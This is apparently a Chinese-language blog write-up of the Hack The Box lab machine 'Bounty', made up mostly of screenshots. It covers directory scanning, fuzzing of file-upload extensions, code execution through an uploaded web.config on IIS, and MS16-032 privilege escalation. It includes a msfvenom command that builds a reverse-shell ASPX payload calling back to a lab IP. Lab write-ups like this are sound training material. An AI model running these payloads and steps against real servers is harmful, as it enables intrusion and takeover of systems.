---
title: "HTB · Bounty"
published: 2024-10-11T14:40:00.000+00:00
description: "目录扫描要仔细，gobuster最开始没扫出来，添加aspx后缀后扫出了： 还有一个： 先上传一个试试： msfvenom -p windows/shell reverse tcp LHOST=10.10.16.15 lPORT=8888 "
category: "HTB"
tags: ["Windows"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

## 获取立足点

目录扫描要仔细，gobuster最开始没扫出来，添加aspx后缀后扫出了：

![](./img-03.webp)

还有一个：

![](./img-04.webp)

先上传一个试试：

![](./img-05.webp)

![](./img-06.webp)

msfvenom -p windows/shell_reverse_tcp LHOST=10.10.16.15 lPORT=8888 -f aspx -o cxk.aspx

![](./img-07.webp)

看样子是后端校验：

![](./img-08.webp)

这里是没想到的，我一直以为是常见的IIS解析漏洞，但是发现不行，后面看了一下官方文档，这里要FUZZ一下后缀，看看能上传哪些后缀：

![](./img-09.webp)

/SecLists-2023.2/Fuzzing/extensions-skipfish.fuzz.txt

发现congfig是可以使用的：

![](./img-10.webp)

这个后缀在IIS7.0以上是可以getshell的：

[https://003random.com/posts/archived/2018/05/22/rce-by-uploading-a-web-config/](https://003random.com/posts/archived/2018/05/22/rce-by-uploading-a-web-config/)

同时可以在github找到相关项目：

https://github.com/0xPurpl3john/web.config

![](./img-11.webp)

![](./img-12.webp)

![](./img-13.webp)

## 提权

![](./img-14.webp)

也是没有补丁的：

![](./img-15.webp)

[https://github.com/zcgonvh/MS16-032/releases/tag/Release](https://github.com/zcgonvh/MS16-032/releases/tag/Release)

运行之前需要重新弹个shell:

![](./img-16.webp)

![](./img-17.webp)

![](./img-18.webp)

![](./img-19.webp)

![](./img-20.webp)